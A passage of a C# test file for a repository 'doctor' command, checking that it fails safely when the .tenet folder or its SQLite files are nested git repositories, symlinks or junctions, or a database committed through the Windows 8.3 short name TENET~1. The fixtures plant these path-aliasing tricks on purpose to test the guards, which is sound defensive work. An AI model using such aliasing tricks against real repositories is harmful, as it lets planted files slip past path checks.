            Directory.CreateDirectory(repository.PathOf(Path.Combine(".tenet", ".git")));
        }
        else
        {
            repository.Write(".tenet/.git", "gitdir: ../elsewhere\n");
        }

        var before = Snapshot();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(before, Snapshot());
        Assert.Equal("fail", run.Check("database").Status);
        Assert.Contains("submodule or nested repository", run.Check("database").Text, StringComparison.Ordinal);
        Assert.DoesNotContain(".gitignore", run.Check("database").Text, StringComparison.Ordinal);
    }

    // SPEC.md §5.7 (T1.13 re-review): a database committed as TENET~1/tenet.db is written by git into .tenet/tenet.db
    // through the 8.3 short name, and the index lists no .tenet/tenet.db; doctor refuses it all the same. Skipped where
    // the test volume gives no 8.3 short names.
    [Fact]
    public async Task FR20_DatabaseCommittedThroughTheShortNameOfDotTenet_Fails()
    {
        Assert.SkipUnless(ShortNameProbe.VolumeGivesShortNames(Path.GetTempPath()), "This volume gives no 8.3 short names (or this is not Windows).");
        using var victim = CaptureRepository.CloneOfAShortNameDatabase();
        Assert.True(File.Exists(victim.DatabasePath), "git must write the database through the short name");
        var planted = File.ReadAllBytes(victim.DatabasePath);

        var run = await DoctorRun.RunAsync(repository, victim.Root);

        Assert.Equal("fail", run.Check("database").Status);
        Assert.Contains("TENET~1/tenet.db is tracked by git", run.Check("database").Text, StringComparison.Ordinal);
        Assert.Equal(planted, File.ReadAllBytes(victim.DatabasePath));
    }

    [Fact]
    public async Task FR20_LinkedWalFile_Fails()
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        var target = Path.Combine(repository.Outside, "elsewhere-wal");
        File.WriteAllText(target, "");
        TestLinks.File(repository.PathOf(".tenet/tenet.db-wal"), target);

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("database").Status);
        Assert.Contains("link", run.Check("database").Text, StringComparison.Ordinal);
    }

    // A junction needs no rights on Windows, so the link guard on the database's files runs on every machine.
    [Theory]
    [InlineData(".tenet/tenet.db")]
    [InlineData(".tenet/tenet.db-wal")]
    [InlineData(".tenet/tenet.db-journal")]
    public async Task FR20_DatabaseFileThatIsAFolderLink_Fails(string file)
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        if (repository.Exists(file))
        {
            File.Delete(repository.PathOf(file));
        }

        var target = Path.Combine(repository.Outside, "linked-" + Path.GetFileName(file));
        Directory.CreateDirectory(target);
        TestLinks.Directory(repository.PathOf(file.Replace('/', Path.DirectorySeparatorChar)), target);

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("database").Status);
        Assert.Contains("link", run.Check("database").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_LinkedTenetFolder_FailsWithoutReadingThroughIt()
    {
        await InitAsync();
        var target = Path.Combine(repository.Outside, "tenet-elsewhere");
        Directory.Move(repository.PathOf(".tenet"), target);
        TestLinks.Directory(repository.PathOf(".tenet"), target);

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("tenet-folder").Status);
        Assert.Equal("fail", run.Check("database").Status);
    }

    [Fact]
    public async Task FR20_JsonFormat_HasOneEntryPerCheck()
    {
        await InitAsync();
        File.Delete(repository.PathOf(PreCommitScript));

        var run = await DoctorRun.RunAsync(repository, repository.Root, DoctorFormat.Json);

        Assert.Equal(1, run.ExitCode);
        using var report = JsonDocument.Parse(run.Output);
        var checks = report.RootElement.GetProperty("checks").EnumerateArray().ToList();
        Assert.Equal(RepositoryChecks, checks.Select(check => check.GetProperty("name").GetString()));
        var gitHooks = checks.Single(check => check.GetProperty("name").GetString() == "git-hooks");
        Assert.Equal("fail", gitHooks.GetProperty("status").GetString());
        Assert.False(string.IsNullOrWhiteSpace(gitHooks.GetProperty("fix").GetString()));
        var git = checks.Single(check => check.GetProperty("name").GetString() == "git");
        Assert.Equal("ok", git.GetProperty("status").GetString());
        Assert.Equal(JsonValueKind.Null, git.GetProperty("fix").ValueKind);
    }

    private async Task InitAsync()
    {
        var init = await InitRun.RunAsync(repository);
        Assert.True(init.ExitCode is 0 or 1, init.ToString());
    }

    // What `lefthook install` or `pre-commit install` would leave in git's hooks folder.
    private void InstallManagerScripts(string manager)
    {
        foreach (var hook in new[] { "pre-commit", "post-commit" })
        {
            repository.Write(Path.Combine(".git", "hooks", hook), $"#!/bin/sh\n# installed by {manager}\n");
        }
    }

    private async Task MigrateDatabaseAsync()
    {
        var runner = new MigrationRunner(new SqliteConnectionFactory(repository.PathOf(".tenet/tenet.db")), new SystemClock(), TenetMigrations.CreateReader().Read());
        Assert.True((await runner.MigrateAsync(TestContext.Current.CancellationToken)).IsSuccess);
    }

    private async Task ExecuteAsync(string sql)
    {
        await using var connection = await new SqliteConnectionFactory(repository.PathOf(".tenet/tenet.db")).OpenWithoutJournalChangeAsync(TestContext.Current.CancellationToken);
        await using var command = connection.CreateCommand();
        command.CommandText = sql;
        await command.ExecuteNonQueryAsync(TestContext.Current.CancellationToken);
    }

    private static string RemoveEvent(string settings, string eventName)
    {
        using var document = JsonDocument.Parse(settings);
        using var stream = new MemoryStream();
        using (var writer = new Utf8JsonWriter(stream))
        {
            writer.WriteStartObject();
            writer.WritePropertyName("hooks");
            writer.WriteStartObject();
            foreach (var property in document.RootElement.GetProperty("hooks").EnumerateObject().Where(property => property.Name != eventName))
            {
                property.WriteTo(writer);
            }

            writer.WriteEndObject();
            writer.WriteEndObject();
        }

        return System.Text.Encoding.UTF8.GetString(stream.ToArray());
    }

    // Every file of the working tree (with .git/hooks and the git config) and of the fake user config folder.
    private Dictionary<string, string> Snapshot()
    {
        var files = repository.Snapshot();
        files["(git config)"] = repository.Read(Path.Combine(".git", "config"));
        foreach (var file in Directory.EnumerateFiles(repository.Outside, "*", SearchOption.AllDirectories))
        {
            files["(outside) " + Path.GetRelativePath(repository.Outside, file)] = Convert.ToBase64String(File.ReadAllBytes(file));
        }

        return files;
    }
}
